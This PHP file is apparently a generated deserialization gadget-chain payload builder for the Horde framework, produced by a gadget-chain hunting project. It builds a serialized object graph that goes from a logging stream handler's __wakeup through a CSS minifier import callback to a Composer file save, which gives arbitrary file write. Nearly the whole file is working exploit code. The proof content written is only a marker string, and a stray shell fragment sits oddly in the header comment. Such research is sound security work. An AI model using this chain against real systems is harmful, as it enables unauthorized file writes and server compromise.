<?php
/**
 * PHP deserialization-chain payload generator
 * project: horde  chain: fw-2
 * chain: FW-2: Horde_Log_Handler_Stream::__wakeup -> @fopen() string conversion -> CssParser::_minify import callback -> ComposerJsonFile::save -> file_put_contents. set -u cd "$(dirname "$0")/../.."
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-2.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Horde_Log_Handler_Stream {
    public $_options;
    public $_filters;
    public $_formatter;
    public $_stream;
    public $_mode;
    public $_streamOrUrl;
}

#[\AllowDynamicProperties]
class Horde_CssMinify_CssParser {
    public $_data;
    public $_opts;
}

#[\AllowDynamicProperties]
class Horde_Log_Logger {
    public $p0;
    public $p1;
    public $p2;
}

#[\AllowDynamicProperties]
class Horde_Log_Handler_Null {
    public $_options;
    public $_filters;
}
}

namespace Horde\Composer {
#[\AllowDynamicProperties]
class ComposerJsonFile {
    public $composerJson;
    public $filePath;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Horde_Log_Handler_Stream'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_options", "\x00*\x00_filters", "\x00*\x00_formatter", "\x00*\x00_stream", "\x00*\x00_mode", "\x00*\x00_streamOrUrl"];
setp($v1, "_options", ["ident" => ""]);
setp($v1, "_filters", []);
setp($v1, "_formatter", null);
setp($v1, "_stream", null);
setp($v1, "_mode", "r");
$v8 = (new \ReflectionClass('Horde_CssMinify_CssParser'))->newInstanceWithoutConstructor();
$v8->__props = ["\x00*\x00_data", "\x00*\x00_opts"];
setp($v8, "_data", ["file:///data/phpggc-hunt/projects/horde/expand/gen/../../vendor/horde/cssminify/test/unit/fixtures/with-imports.css" => "/data/phpggc-hunt/projects/horde/expand/gen/../../vendor/horde/cssminify/test/unit/fixtures/with-imports.css"]);
$v13 = (new \ReflectionClass('Horde\\Composer\\ComposerJsonFile'))->newInstanceWithoutConstructor();
$v13->__props = ["\x00Horde\\Composer\\ComposerJsonFile\x00composerJson", "\x00Horde\\Composer\\ComposerJsonFile\x00filePath"];
$v14 = new \stdClass();
$v14->__props = ["marker"];
$v14->marker = "HUNT_X_FW2";
setp($v13, "composerJson", $v14);
setp($v13, "filePath", "/data/phpggc-hunt/projects/horde/expand/gen/../../expand/proof/fw-2.txt");
$v18 = (new \ReflectionClass('Horde_Log_Logger'))->newInstanceWithoutConstructor();
$v18->__props = [0, 1, 2];
setp($v18, "p0", 1);
setp($v18, "p1", []);
$v22 = (new \ReflectionClass('Horde_Log_Handler_Null'))->newInstanceWithoutConstructor();
$v22->__props = ["\x00*\x00_options", "\x00*\x00_filters"];
setp($v22, "_options", ["ident" => ""]);
setp($v22, "_filters", []);
setp($v18, "p2", [0 => $v22]);
setp($v8, "_opts", ["import" => [0 => $v13, 1 => "save"], "logger" => $v18]);
setp($v1, "_streamOrUrl", $v8);

echo hunt_ws($v1);
}
